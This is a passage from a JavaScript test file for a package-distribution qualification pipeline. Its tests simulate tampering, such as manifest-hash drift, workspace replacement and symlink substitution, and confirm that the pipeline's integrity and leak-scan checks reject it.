    removeFinalCandidateFixture(fixture.root);
  }
});

test('distribution post-promotion verification rejects a stale final-manifest hash', async () => {
  const fixture = createFinalCandidateFixture();
  try {
    const run = createDistributionRunFixture(fixture, 'stale-final-manifest');
    await assert.rejects(
      runDistributionQualification(run.options, {
        commandNow: monotonicNow(),
        now: monotonicNow(),
        runBrowser: markedBrowserStub(),
        runProcess: markedProcessStub(),
        promoteEvidence(stagingRoot, evidenceRoot) {
          fs.renameSync(stagingRoot, evidenceRoot);
          const manifestPath = path.join(evidenceRoot, 'final-artifact-manifest.json');
          const manifest = JSON.parse(fs.readFileSync(manifestPath, 'utf8'));
          manifest.artifacts.report.sha256 = '0'.repeat(64);
          fs.chmodSync(manifestPath, 0o600);
          fs.chmodSync(`${manifestPath}.sha256`, 0o600);
          fs.writeFileSync(manifestPath, canonicalJson(manifest));
          fs.writeFileSync(
            `${manifestPath}.sha256`,
            `${measurement(manifestPath).sha256}  final-artifact-manifest.json\n`,
          );
          fs.chmodSync(manifestPath, 0o444);
          fs.chmodSync(`${manifestPath}.sha256`, 0o444);
        },
      }),
      /published final artifact manifest identity drift/,
    );
    assert.equal(fs.existsSync(run.evidenceRoot), false);
    assert.equal(fs.existsSync(path.join(run.storageRoot, 'candidate')), false);
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('distribution publication rejects a workspace root replaced during promotion', async () => {
  const fixture = createFinalCandidateFixture();
  try {
    const run = createDistributionRunFixture(fixture, 'storage-root-replacement');
    const displacedRoot = `${run.storageRoot}.displaced`;
    await assert.rejects(
      runDistributionQualification(run.options, {
        commandNow: monotonicNow(),
        now: monotonicNow(),
        runBrowser: markedBrowserStub(),
        runProcess: markedProcessStub(),
        promoteEvidence(stagingRoot, evidenceRoot) {
          fs.renameSync(run.storageRoot, displacedRoot);
          fs.mkdirSync(run.storageRoot, { mode: 0o700 });
          fs.renameSync(
            path.join(displacedRoot, path.basename(stagingRoot)),
            path.join(displacedRoot, path.basename(evidenceRoot)),
          );
        },
      }),
      /evidence parent identity changed/,
    );
    assert.deepEqual(fs.readdirSync(run.storageRoot), []);
    assert.equal(fs.existsSync(path.join(displacedRoot, path.basename(run.evidenceRoot))), false);
  } finally {
    for (const candidate of [fixture.root, `${fixture.root}.displaced`]) {
      removeFinalCandidateFixture(candidate);
    }
  }
});

test('distribution final leak scan includes report, freeze, re-attestation, and checksum artifacts', async () => {
  const fixture = createFinalCandidateFixture();
  try {
    const run = createDistributionRunFixture(fixture, 'final-leak-scan');
    const scans = [];
    const result = await runDistributionQualification(run.options, {
      auditGeneratedEvidence(options) {
        scans.push({
          root: options.root,
          excludedPaths: [...(options.excludedPaths ?? [])],
          excludedFiles: [...(options.excludedFiles ?? [])],
          files: listRelativeFiles(options.root, options),
        });
        return auditGeneratedEvidence(options);
      },
      commandNow: monotonicNow(),
      now: monotonicNow(),
      runBrowser: markedBrowserStub(),
      runProcess: markedProcessStub(),
    });
    assert.equal(scans.length, 5);
    const finalScan = scans[1];
    assert.deepEqual(finalScan.excludedPaths, []);
    assert.deepEqual(finalScan.excludedFiles, [
      path.join(finalScan.root, 'audits/generated-evidence-leak-audit.json'),
      path.join(finalScan.root, 'audits/generated-evidence-leak-audit-final.json'),
    ]);
    for (const required of [
      'SUMMARY.md',
      'SUMMARY.md.sha256',
      'candidate-reattestations.json',
      'distribution-qualification-report.json',
      'distribution-qualification-report.json.sha256',
      'evidence-inventory.json',
      'evidence-inventory.json.sha256',
      'freeze-record.json',
      'freeze-record.json.sha256',
      'post-freeze-attestation.json',
      'post-freeze-attestation.json.sha256',
      'candidate-reattestations.json.sha256',
    ]) {
      assert.ok(finalScan.files.includes(required), `final leak scan omitted ${required}`);
    }
    const manifestScan = scans[2];
    assert.ok(manifestScan.files.includes('final-artifact-manifest.json'));
    assert.ok(manifestScan.files.includes('final-artifact-manifest.json.sha256'));
    const completedScan = scans[3];
    assert.ok(completedScan.files.includes('completed-evidence.json'));
    assert.ok(completedScan.files.includes('completed-evidence.json.sha256'));
    assert.equal(completedScan.files.includes('terminal-evidence-envelope.json'), false);
    const completeTreeScan = scans[4];
    assert.deepEqual(completeTreeScan.excludedPaths, []);
    assert.deepEqual(completeTreeScan.excludedFiles, []);
    assert.ok(completeTreeScan.files.includes('terminal-evidence-envelope.json'));
    assert.ok(completeTreeScan.files.includes('terminal-evidence-envelope.json.sha256'));
    const retained = JSON.parse(fs.readFileSync(result.fullTreeLeakAudit.path, 'utf8'));
    assert.equal(retained.schema, 'cdr3po.distribution-full-tree-leak-audit/1');
    assert.equal(retained.status, 'passed');
    assert.equal(retained.terminalEnvelope.sha256, measurement(path.join(run.evidenceRoot, 'terminal-evidence-envelope.json')).sha256);
    assert.equal(retained.terminalEnvelopeChecksum.sha256, measurement(path.join(run.evidenceRoot, 'terminal-evidence-envelope.json.sha256')).sha256);
    assert.equal(retained.evidenceInventory.sha256, buildEvidenceInventory(run.evidenceRoot).aggregateSha256);
    assert.equal(result.fullTreeLeakAudit.path.startsWith(`${run.evidenceRoot}${path.sep}`), false);
    assert.equal(fs.statSync(result.fullTreeLeakAudit.path).mode & 0o7777, 0o444);
    assert.equal(fs.readFileSync(`${result.fullTreeLeakAudit.path}.sha256`, 'utf8'),
      `${result.fullTreeLeakAudit.sha256}  full-tree-leak-audit.json\n`);
    assert.equal(result.terminalEvidenceAuthority.status, 'DISTRIBUTION_QUALIFIED_CONTROLLED_PUBLICATION_BLOCKED');
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('distribution rechecks query paths for late symlink substitution before freeze', async () => {
  const fixture = createFinalCandidateFixture();
  try {
    const run = createDistributionRunFixture(fixture, 'query-path-drift');
    let mutated = false;
    await assert.rejects(
      runDistributionQualification(run.options, {
        auditGeneratedEvidence(options) {
          if (!mutated) {
            const queries = run.options.query_root;
            fs.renameSync(queries, `${queries}.original`);
            fs.symlinkSync(`${queries}.original`, queries, 'dir');
            mutated = true;
          }
          return auditGeneratedEvidence(options);
        },
        commandNow: monotonicNow(),
        now: monotonicNow(),
        runBrowser: markedBrowserStub(),
        runProcess: markedProcessStub(),
      }),
      /query.*symbolic links/,
    );
    assert.equal(mutated, true);
    assert.equal(fs.existsSync(run.evidenceRoot), false);
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

for (const [phase, expected] of [
  ['initial audit', /controlled digest index drift after generated-evidence audit/],
  ['terminal audit', /controlled digest index drift before publication/],
]) {
  test(`distribution rejects same-length digest index drift at the ${phase}`, async () => {
    const fixture = createFinalCandidateFixture();
    try {
      const run = createDistributionRunFixture(fixture, 'controlled-digest-drift');
      let changed = false;
      await assert.rejects(
        runDistributionQualification(run.options, {
          auditGeneratedEvidence(options) {
            const result = auditGeneratedEvidence(options);
            if (!changed && (phase === 'initial audit' || fs.existsSync(path.join(options.root, 'terminal-evidence-envelope.json')))) {
              const file = run.options.controlled_digest_index;
              const index = JSON.parse(fs.readFileSync(file, 'utf8'));
              index.entries[0].sha256 = sha256TextForFixture('different contents');
              writeCanonicalJson(file, index);
              changed = true;
            }
            return result;
          },
          commandNow: monotonicNow(),
          now: monotonicNow(),
          runBrowser: markedBrowserStub(),
          runProcess: markedProcessStub(),
        }), expected,
      );
      assert.equal(changed, true);
      assert.equal(fs.existsSync(run.evidenceRoot), false);
      assert.equal(fs.existsSync(`${run.evidenceRoot}.full-tree-audit`), false);
      assert.equal(fs.existsSync(path.join(run.storageRoot, 'candidate')), false);
    } finally {
      removeFinalCandidateFixture(fixture.root);
    }
  });
}

test('distribution preflight enforces workspace containment, the supplied index digest, and category coverage', async () => {
  const fixture = createFinalCandidateFixture();
  const outside = createFinalCandidateFixture();
  try {
    const run = createDistributionRunFixture(fixture, 'storage-inputs');
    const dependencies = {
      now: monotonicNow(),
      runProcess: markInjectedTestRunner(() => assert.fail('preflight must run before commands')),
    };
    await assert.rejects(
      runDistributionQualification({ ...run.options, candidate: outside.candidatePath }, dependencies),
      /candidate must be below the qualification workspace/,
    );
    await assert.rejects(
      runDistributionQualification({ ...run.options, controlled_digest_index_sha256: '0'.repeat(64) }, dependencies),
      /controlled digest index differs from review/,
    );
    writeCanonicalJson(run.options.controlled_digest_index, {
      schema: 'cdr3po.controlled-digest-index/1', entries: [],
    });
    await assert.rejects(runDistributionQualification({
      ...run.options, controlled_digest_index_sha256: measurement(run.options.controlled_digest_index).sha256,
    }, dependencies), /digest index lacks required category coverage/);
    assert.equal(fs.existsSync(run.evidenceRoot), false);
  } finally {
    removeFinalCandidateFixture(fixture.root);
    removeFinalCandidateFixture(outside.root);
  }
});

test('distribution refuses intact #13 handoff bytes when the workspace inode changed', async () => {
  const fixture = createFinalCandidateFixture();
  const displaced = `${fixture.root}.displaced`;
  try {
    const run = createDistributionRunFixture(fixture, 'workspace-handoff');
    fs.renameSync(fixture.root, displaced);
    fs.mkdirSync(fixture.root, { mode: 0o700 });
    for (const name of fs.readdirSync(displaced)) {
      fs.renameSync(path.join(displaced, name), path.join(fixture.root, name));
    }
    await assert.rejects(runDistributionQualification(run.options, {
      now: monotonicNow(),
      runProcess: markInjectedTestRunner(() => assert.fail('workspace handoff must be checked before commands')),
    }), /workspace.*(?:binding drift|identity changed)/i);
    assert.equal(fs.existsSync(run.evidenceRoot), false);
  } finally {
    removeFinalCandidateFixture(fixture.root);
    removeFinalCandidateFixture(displaced);
  }
});

test('controlled digest audit fails closed when the opened index is renamed during the snapshot', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-controlled-digest-snapshot-'));
  const candidateRoot = path.join(root, 'candidate');
  const indexPath = path.join(root, 'controlled-digests.json');
  fs.mkdirSync(candidateRoot);
  fs.writeFileSync(path.join(candidateRoot, 'package.json'), '{}\n');
  writeCanonicalJson(indexPath, {
    entries: [],
    schema: 'cdr3po.controlled-digest-index/1',
  });
  const replacement = canonicalJson({
    entries: [{
      approvedPackagePaths: [],
      category: 'replacement',
      chunkSha256: [],
      evidenceId: 'replacement',
      sha256: 'f'.repeat(64),
    }],
    schema: 'cdr3po.controlled-digest-index/1',
  });
  const originalReadSync = fs.readSync;
  let substituted = false;
  fs.readSync = function substituteDigestIndex(fd, ...rest) {
    if (!substituted && fs.readlinkSync(`/proc/self/fd/${fd}`) === indexPath) {
      fs.renameSync(indexPath, `${indexPath}.opened`);
      fs.writeFileSync(indexPath, replacement);
      substituted = true;
    }
    return originalReadSync.call(this, fd, ...rest);
  };
  try {
    assert.throws(() => auditGeneratedEvidence({
      root: candidateRoot,
      controlledDigestIndexPath: indexPath,
    }), /controlled digest index changed during read/);
    assert.equal(substituted, true);
    assert.notEqual(measurement(`${indexPath}.opened`).sha256, measurement(indexPath).sha256);
  } finally {
    fs.readSync = originalReadSync;
    fs.rmSync(root, { force: true, recursive: true });
  }
});

function listRelativeFiles(rootInput, { excludedPaths = [], excludedFiles = [] } = {}) {
  const root = path.resolve(rootInput);
  const excludedDirectories = new Set(excludedPaths.map((entry) => path.resolve(entry)));
  const excludedFileSet = new Set(excludedFiles.map((entry) => path.resolve(entry)));
  const files = [];
  function visit(directory) {
    for (const entry of fs.readdirSync(directory, { withFileTypes: true })) {
      const absolute = path.join(directory, entry.name);
      if (excludedDirectories.has(absolute)) continue;
      if (entry.isDirectory()) visit(absolute);
      else if (entry.isFile() && !excludedFileSet.has(absolute)) {
        files.push(path.relative(root, absolute).split(path.sep).join('/'));
      }
    }
  }
  visit(root);
  return files.sort();
}

function createDistributionRunFixture(fixture, name) {
  const storageRoot = fixture.root;
  const evidenceRoot = path.join(storageRoot, `evidence-${name}`);
  const queryRoot = path.join(fixture.root, `queries-${name}`);
  const { controlledDigestIndex } = fixture;
  for (const file of [fixture.candidatePath, fixture.candidateReceiptPath, fixture.stageReceiptPath,
    fixture.actualPackJsonPath, fixture.qualificationContractPath, fixture.preparationReceiptPath,
    fixture.qualificationReportPath, fixture.qualificationSummaryPath, fixture.adapterMutationEvidencePath,
    path.join(fixture.packageRoot, 'references/manifest.json'),
    path.join(fixture.packageRoot, 'npm/dist/cdr3po.wasm')]) fs.chmodSync(file, 0o444);
  fs.mkdirSync(queryRoot);
  fs.writeFileSync(path.join(queryRoot, 'human-igh.fa'), '>human\nATGC\n');
  fs.writeFileSync(path.join(queryRoot, 'mouse-igh.fa'), '>mouse\nATGC\n');
  return {
    storageRoot,
    evidenceRoot,
    options: {
      candidate: fixture.candidatePath,
      candidate_receipt: fixture.candidateReceiptPath,
      stage_receipt: fixture.stageReceiptPath,
      actual_pack_json: fixture.actualPackJsonPath,
      qualification_contract: fixture.qualificationContractPath,
      preparation_receipt: fixture.preparationReceiptPath,
      qualification_report: fixture.qualificationReportPath,
      qualification_summary: fixture.qualificationSummaryPath,
      evidence_root: evidenceRoot,
      query_root: queryRoot,
      controlled_digest_index: controlledDigestIndex,
      controlled_digest_index_sha256: measurement(controlledDigestIndex).sha256,
    },
  };
}

function writeDistributionDigestIndex(storageRoot) {
  const controlledDigestIndex = path.join(storageRoot, 'controlled-digests.json');
  writeCanonicalJson(controlledDigestIndex, {
    entries: ['references', 'corpus', 'oracle-inputs', 'oracle-outputs', 'upstream-downloads', 'rights-captures']
      .map((category) => ({
        approvedPackagePaths: [], category, evidenceId: `fixture-${category}`,
        sha256: sha256TextForFixture(`file-${category}`),
        chunkSha256: [{ bytes: 64, sha256: sha256TextForFixture(`chunk-${category}`) }],
      })),
    schema: 'cdr3po.controlled-digest-index/1',
  });
  return controlledDigestIndex;
}

function sha256TextForFixture(text) {
  return crypto.createHash('sha256').update(text).digest('hex');
}

function successfulProcessStub(command, args, options) {
  const argv = [command, ...args];
  if (options.label === 'npm lock bootstrap' || options.label === 'bun lock bootstrap') {
    writeFixtureConsumerLock(options.cwd, options.label.startsWith('npm') ? 'npm' : 'bun');
  }
  if (options.label === 'npm locked install' || options.label === 'bun locked install') {
    installFixturePackage(options.cwd);
  }
  if (options.label.endsWith('installed consumer checks')) {
    return {
      status: 0,
      stdout: Buffer.from(`${JSON.stringify(installedConsumerBehavior(
        options.label.startsWith('npm') ? 'npm' : 'bun',
        args.at(-1),
      ))}\n`),
      stderr: Buffer.alloc(0),
    };
  }
  if (options.label.includes('installed export import audit')) {
    return {
      status: 0,
      stdout: Buffer.from(`${JSON.stringify({
        runtimeExports: installedExportRuntimeNames(args.at(-1)),
        sideEffects: { instantiations: 0, fetches: 0, workers: 0 },
      })}\n`),
      stderr: Buffer.alloc(0),
    };
  }
  if (argv.at(-1) === '--version') {
    return { status: 0, stdout: Buffer.from('fixture-toolchain-version\n'), stderr: Buffer.alloc(0) };
  }
  return { status: 0, stdout: Buffer.alloc(0), stderr: Buffer.alloc(0) };
}

function writeFixtureConsumerLock(projectRoot, runtime) {
  const packageJson = JSON.parse(fs.readFileSync(path.join(projectRoot, 'package.json'), 'utf8'));
  const specifier = packageJson.dependencies['@axonflux/cdr3po-wasm'];
  const candidatePath = specifier.slice('file:'.length);
  const candidate = inspectCandidateTarball(fs.readFileSync(candidatePath));
  const candidatePackage = JSON.parse(candidate.contents.get('package.json').toString('utf8'));
  const integrity = `sha512-${crypto.createHash('sha512').update(fs.readFileSync(candidatePath)).digest('base64')}`;
  if (runtime === 'npm') {
    fs.writeFileSync(
      path.join(projectRoot, 'package-lock.json'),
      canonicalJson({
        lockfileVersion: 3,
        name: packageJson.name,
        packages: {
          '': {
            dependencies: packageJson.dependencies,
            name: packageJson.name,
            version: packageJson.version,
          },
          'node_modules/@axonflux/cdr3po-wasm': {
            engines: candidatePackage.engines,
            integrity,
            license: candidatePackage.license,
            resolved: `file:${relativeSpecifier(projectRoot, candidatePath)}`,
            version: candidatePackage.version,
          },
        },
        requires: true,
        version: packageJson.version,
      }),
    );
    return;
  }
  fs.writeFileSync(
    path.join(projectRoot, 'bun.lock'),
    [
      '{',
      '  "lockfileVersion": 2,',
      '  "configVersion": 1,',
      '  "workspaces": {',
      '    "": {',
      `      "name": ${JSON.stringify(packageJson.name)},`,
      '      "dependencies": {',
      `        "@axonflux/cdr3po-wasm": ${JSON.stringify(specifier)},`,
      '      },',
      '    },',
      '  },',
      '  "packages": {',
      `    "@axonflux/cdr3po-wasm": [${JSON.stringify(`@axonflux/cdr3po-wasm@${candidatePath}`)}, {}, ${JSON.stringify(integrity)}],`,
      '  },',
      '}',
      '',
    ].join('\n'),
  );
}

function installedExportRuntimeNames(runtimeUrl) {
  const pathname = new URL(runtimeUrl).pathname;
  if (pathname.endsWith('/direct.js')) return ['createDirectAnnotator'];
  if (pathname.endsWith('/worker.js')) return ['createWorkerAnnotator'];
  return [
    'CDR3PO_ERROR_CODES',
    'COMPARED_FIELDS',
    'COMPATIBILITY_PROFILES',
    'Cdr3poError',
    'PACKAGE_METADATA',
    'PACKAGE_NAME',
    'PUBLICATION_STATUS',
    'REFERENCE_PACKS',
    'RESEARCH_ONLY',
    'RUNTIME_LIMITS',
    'USE_LIMITATION',
    'VERSION',
    'isCdr3poError',
  ];
}

function injectedProcessStub(command, args, options) {
  if (options.label === 'root import side-effect audit') {
    return spawnProcess(command, args, options);
  }
  return successfulProcessStub(command, args, options);
}

function markedProcessStub() {
  return markInjectedTestRunner(injectedProcessStub);
}

function spawnProcess(command, args, options) {
  const result = spawnSync(command, args, {
    cwd: options.cwd,
    env: options.env,
    encoding: null,
    maxBuffer: 16 * 1024 * 1024,
  });
  if (result.error) throw result.error;
  return {
    status: result.status ?? 1,
    stdout: Buffer.from(result.stdout ?? []),
    stderr: Buffer.from(result.stderr ?? []),
  };
}

function markedBrowserStub() {
  return markInjectedTestRunner(successfulBrowserStub);
}

async function successfulBrowserStub({
  candidatePath,
  receiptPath,
  contractPath,
  inventoryPath,
  workspace,
  queryRoot,
  fixturePath,
  toolingPaths,
}) {
  const contract = JSON.parse(fs.readFileSync(contractPath, 'utf8'));
  const inventory = JSON.parse(fs.readFileSync(inventoryPath, 'utf8'));
  const projectRoot = path.join(workspace, 'project');
  const playwrightRoot = path.join(workspace, 'browser-evidence', 'playwright');
  fs.mkdirSync(playwrightRoot, { recursive: true, mode: 0o700 });
  const report = {
    console: [],
    failedRequests: [],
    pageErrors: [],
    report: {
      status: 'passed',
      cleanup: {
        complete: true,
        unsettled: 0,
        resources: {
          activeDirect: 0,
          activeWorkers: 0,
          pendingWorkerRequests: 0,
        },
        nativeWorkers: { active: 0, created: 1, terminated: 1 },
      },
      errors: {
        workerProtocol: { code: 'WORKER_PROTOCOL_ERROR' },
      },
      workerProtocol: {
        pendingShared: true,
        futureShared: true,
      },
    },
    requests: [{ resourceType: 'document', url: 'http://127.0.0.1:4173/' }],
    responses: [{ contentType: 'text/html; charset=utf-8', status: 200, url: 'http://127.0.0.1:4173/' }],
    status: 'passed',
    toolchain: browserToolchainFixture(),
  };
  const buildReport = { schema: 'cdr3po.browser-build-verification/1', status: 'passed' };
  const buildReportPath = path.join(workspace, 'browser-build-report.json');
  const installedInventoryPath = path.join(workspace, 'installed-inventory.json');
  const reportPath = path.join(playwrightRoot, 'report.json');
  const screenshotPath = path.join(playwrightRoot, 'browser-example.png');
  fs.mkdirSync(projectRoot, { recursive: true, mode: 0o700 });
  fs.writeFileSync(reportPath, canonicalJson(report));
  fs.writeFileSync(screenshotPath, Buffer.from('fixture-browser-screenshot'));
  fs.writeFileSync(buildReportPath, canonicalJson(buildReport));
  fs.writeFileSync(installedInventoryPath, canonicalJson(inventory));
  fs.writeFileSync(path.join(workspace, 'npm-install.log'), 'fixture install\n');
  fs.writeFileSync(path.join(workspace, 'vite-build.log'), 'fixture build\n');
  fs.writeFileSync(path.join(workspace, 'browser-smoke.log'), 'fixture smoke\n');
  const validationPath = path.join(workspace, 'browser-validation-evidence.json');
  const browserNode = fs.realpathSync.native(distributionExecutionContract(path.join(workspace, 'evidence')).browser.node);
  const browserNpmCli = fs.realpathSync.native(distributionExecutionContract(path.join(workspace, 'evidence')).browser.npmCli);
  const python = fs.realpathSync.native(distributionExecutionContract(path.join(workspace, 'evidence')).browser.python);
  const playwright = path.resolve('.pixi/envs/browser-example-validate/lib/python3.14/site-packages/playwright');
  const viteCli = path.join(projectRoot, 'node_modules/vite/bin/vite.js');
  const browserProcessEnvironment = {
    LC_ALL: 'C',
    TZ: 'UTC',
  };
  const browserInstallEnvironment = {
    ...browserProcessEnvironment,
    npm_config_audit: 'false',
    npm_config_cache: path.join(projectRoot, '.npm-cache'),
    npm_config_fund: 'false',
    npm_config_ignore_scripts: 'true',
    npm_config_logs_dir: path.join(projectRoot, '.npm-logs'),
    npm_config_update_notifier: 'false',
  };
  const commandResult = Object.freeze({
    completedAt: '2026-11-28T12:00:01.000Z',
    exitStatus: 0,
    startedAt: '2026-11-28T12:00:00.000Z',
    stderr: Object.freeze({ bytes: 0, sha256: sha256Bytes(Buffer.alloc(0)) }),
    stdout: Object.freeze({ bytes: 0, sha256: sha256Bytes(Buffer.alloc(0)) }),
    networkConfinement: Object.freeze({
      schema: 'cdr3po.runtime-network-confinement/1',
      status: 'passed',
      mode: 'injected-test-process-runner',
      filesystem: {
        schema: 'cdr3po.filesystem-confinement/1',
        readablePaths: [],
        writablePaths: [],
        privateRuntimePaths: [],
      },
      namespace: Object.freeze({ externalInterfaces: false, loopbackOnly: true }),
      traceFiles: Object.freeze([]),
      descendantProcessTraceCount: 0,
      nonemptyDescendantTraceCount: 0,
      processSyscallCount: 0,
      runtimeExecCount: 0,
      runtimeTraceCount: 0,
      runtimeProcessSyscallCount: 0,
      syscallCount: 0,
      internetSocketCount: 0,
      families: Object.freeze([]),
      executedArgv: Object.freeze([]),
      violations: Object.freeze([]),
    }),
  });
  const toolingRoot = path.join(workspace, 'tooling');
  assert.deepEqual(Object.keys(toolingPaths).sort(), ['playwright', 'server', 'smoke']);
  const smoke = [
    browserNode,
    path.join(toolingRoot, 'browser_example_smoke.mjs'),
    path.join(projectRoot, 'dist'),
    path.join(workspace, 'browser-evidence'),
  ];
  const evidence = {
    browserEvidence: { report: reportPath, screenshot: screenshotPath },
    buildReport,
    buildReportPath,
    candidate: {
      path: candidatePath,
      receiptPath,
      receiptSha256: measurement(receiptPath).sha256,
      sha256After: sha256Bytes(fs.readFileSync(candidatePath)),
      sha256Before: sha256Bytes(fs.readFileSync(candidatePath)),
    },
    commands: {
      build: {
        argv: [browserNode, viteCli, 'build'],
        cwd: projectRoot,
        environment: browserProcessEnvironment,
        result: commandResult,
      },
      install: {
        argv: [browserNode, browserNpmCli, 'ci', '--ignore-scripts', '--no-audit', '--no-fund', '--offline'],
        cwd: projectRoot,
        environment: browserInstallEnvironment,
        result: commandResult,
      },
      smoke: {
        argv: smoke,
        bindAddress: '127.0.0.1',
        cwd: toolingRoot,
        environment: {
          ...browserProcessEnvironment,
          BROWSER_NODE_PATH: browserNode,
          BROWSER_NPM_CLI_PATH: browserNpmCli,
          BROWSER_PYTHON_PATH: python,
          BROWSER_TOOLCHAIN_IDENTITY_JSON: JSON.stringify({
            chrome: contract.toolchain.chromePath, node: browserNode, npmCli: browserNpmCli,
            playwright: fs.realpathSync.native(playwright), python,
          }),
          CHROME_PATH: contract.toolchain.chromePath,
          PLAYWRIGHT_PACKAGE_ROOT: playwright,
          PYTHONDONTWRITEBYTECODE: '1',
          TMPDIR: '/data/tmp/opencode/cdr3po-browser',
        },
        result: commandResult,
      },
    },
    installedInventoryPath,
    installInputs: {
      before: {
        packageJson: { path: path.join(projectRoot, 'package.json'), bytes: 1, sha256: '6'.repeat(64) },
        packageLock: { path: path.join(projectRoot, 'package-lock.json'), bytes: 1, sha256: '7'.repeat(64) },
      },
      after: {
        packageJson: { path: path.join(projectRoot, 'package.json'), bytes: 1, sha256: '6'.repeat(64) },
        packageLock: { path: path.join(projectRoot, 'package-lock.json'), bytes: 1, sha256: '7'.repeat(64) },
      },
    },
    npmCacheSeed: browserNpmCacheSeedFixture(),
    liveInputs: {
      fixture: {
        path: path.resolve(fixturePath),
        ...measurement(path.resolve(fixturePath)),
      },
      queries: Object.fromEntries(
        ['human-igh.fa', 'mouse-igh.fa'].map((filename) => [
          filename,
          {
            path: path.join(queryRoot, filename),
            ...measurement(path.join(queryRoot, filename)),
          },
        ]),
      ),
      tooling: Object.fromEntries(
        Object.entries(toolingPaths).map(([name, source]) => [
          path.basename(source),
          {
            path: source,
            ...measurement(source),
          },
        ]),
      ),
    },
    projectRoot,
    schema: 'cdr3po.browser-validation-evidence/1',
    status: 'passed',
    injectedTestRunner: true,
    toolchain: {
      ...browserToolchainFixture(),
      networkConfinement: distributionToolchainFixture().networkConfinement,
    },
    workspace,
  };
  fs.writeFileSync(validationPath, canonicalJson(evidence));
  return evidence;
}

function installFixturePackage(projectRoot) {
  const packageJson = JSON.parse(fs.readFileSync(path.join(projectRoot, 'package.json'), 'utf8'));
  const specifier = packageJson.dependencies['@axonflux/cdr3po-wasm'];
  assert.ok(specifier.startsWith('file:'));
  const candidatePath = specifier.slice('file:'.length);
  const inventory = inspectCandidateTarball(fs.readFileSync(candidatePath));
  const installedRoot = path.join(projectRoot, 'node_modules/@axonflux/cdr3po-wasm');
  for (const relative of inventory.paths) {
    const destination = path.join(installedRoot, relative);
    fs.mkdirSync(path.dirname(destination), { recursive: true, mode: 0o700 });
    fs.writeFileSync(destination, inventory.contents.get(relative));
  }
}

function exactProfilesFixture() {
  return ['human', 'mouse'].map((organism) => ({
    profile: `${organism}-bcr`, pack: `${organism}-bcr@1`, revision: 5,
    recordSha256: '3'.repeat(64), directWorkerParity: true,
  }));
}

function consumerReportFixture() {
  return { status: 'passed', behavior: { exactProfiles: exactProfilesFixture() } };
}

function installedConsumerBehavior(runtime, inputRoot) {
  const fixtureMeasurement = measurement(path.join(inputRoot, 'fixture.fa'));
  const workerHostMeasurement = measurement(path.join(inputRoot, 'worker-node-host.mjs'));
  return {
    cleanup: {
      complete: true,
      unsettled: 0,
      resources: {
        activeDirect: 0,
        activeWorkers: 0,
        createdDirect: 1,
        createdWorkers: 1,
        terminatedDirect: 1,
        terminatedWorkers: 1,
        workerThreads: { active: 0, created: 1, terminated: 1 },
      },
    },
    direct: {
      disposal: 'idempotent-terminal',
      failures: {
        integrity: { code: 'REFERENCE_INTEGRITY_MISMATCH' },
        queryRequired: { code: 'QUERY_REQUIRED' },
      },
      repeatedDeterministic: true,
      resultSha256: '1'.repeat(64),
    },
    inputBindings: {
      fixture: fixtureMeasurement,
      queries: {
        'human-igh.fa': measurement(path.join(inputRoot, 'queries/human-igh.fa')),
        'mouse-igh.fa': measurement(path.join(inputRoot, 'queries/mouse-igh.fa')),
      },
      workerHost: runtime === 'npm' ? workerHostMeasurement : null,
    },
    exactProfiles: exactProfilesFixture(),
    installedPackageRestoration: { restored: true, workerRuntimeSha256: '4'.repeat(64) },
    queryPreparation: { ambiguityPreserved: true, policy: QUERY_PREPARATION_POLICY, unsupportedScalarsMappedToN: true },
    runtime,
    runtimeLimits: { policy: RUNTIME_LIMIT_POLICY, queryBytes: 8192, queryTransportBytes: 32768 },
    runtimeImmutability: {
      status: 'passed',
      checked: [
        'CDR3PO_ERROR_CODES',
        'COMPARED_FIELDS',
        'COMPATIBILITY_PROFILES',
        'PACKAGE_METADATA',
        'REFERENCE_PACKS',
        'RUNTIME_LIMITS',
      ],
    },
    schema: 'cdr3po.installed-consumer-behavior/1',
    status: 'passed',
    worker: {
      capacity: 2,
      capacityError: { code: 'WORKER_CAPACITY_EXCEEDED' },
      defaultCapacity: 64,
      directParity: true,
      fifo: true,
      protocolFailure: {
        triggering: { code: 'WORKER_PROTOCOL_ERROR' },
        pendingShared: true,
        futureShared: true,
      },
      referenceFailure: { code: 'REFERENCE_INTEGRITY_MISMATCH' },
      queryFailure: { code: 'QUERY_REQUIRED' },
      resourceLimitError: { code: 'RESOURCE_LIMIT_EXCEEDED' },
    },
    workerImplementation: runtime === 'bun' ? 'native-bun-worker' : 'node-worker-thread-browser-host',
  };
}

function distributionCommandReadAuditFixture() {
  return {
    schema: 'cdr3po.distribution-command-read-audit/1',
    status: 'passed',
    candidateReadable: true,
    candidateWritable: false,
    commands: [],
    repositoryRoots: [],
    sensitiveSourceExposures: [],
    unexpectedRepositoryPaths: [],
    unexpectedWritablePaths: [],
  };
}

function monotonicNow() {
  let milliseconds = Date.parse('2026-11-28T12:00:00.000Z');
  return () => {
    const value = new Date(milliseconds);
    milliseconds += 1000;
    return value;
  };
}

function createFinalCandidateFixture({ relocatedPixi = false, documents = {} } = {}) {
  finalCandidateFixtureOrdinal += 1;
  const fixtureIdentity = finalCandidateFixtureOrdinal.toString(16).padStart(40, '0');
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-distribution-binding-'));
  const controlledDigestIndex = writeDistributionDigestIndex(root);
  const workspace = identifyWorkspace(root);
  const packageRoot = path.join(root, 'package');
  const candidatePath = path.join(root, 'axonflux-cdr3po-wasm-1.4.0.tgz');
  const candidateReceiptPath = path.join(root, 'candidate-receipt.json');
  const stageReceiptPath = path.join(root, 'stage-receipt.json');
  const actualPackJsonPath = path.join(root, 'actual-pack.json');
  const qualificationContractPath = path.join(root, 'qualification-contract.json');
  const preparationReceiptPath = path.join(root, 'preparation-receipt.json');
  const qualificationReportPath = path.join(root, 'qualification-report.json');
  const qualificationSummaryPath = path.join(root, 'SUMMARY.md');
  const adapterMutationEvidencePath = path.join(root, 'adapter-mutation-matrix.json');
  const gitExecutable = path.join(root, 'git');
  fs.writeFileSync(gitExecutable, 'fixture git executable\n');
  const gitIdentity = {
    path: gitExecutable,
    ...measurement(gitExecutable),
    version: 'git version 2.47.3',
  };
  const source = {
    repository: 'obenno/cdr3po',
    git: { ...gitIdentity, environment: { LC_ALL: 'C', TZ: 'UTC' } },
    commit: fixtureIdentity,
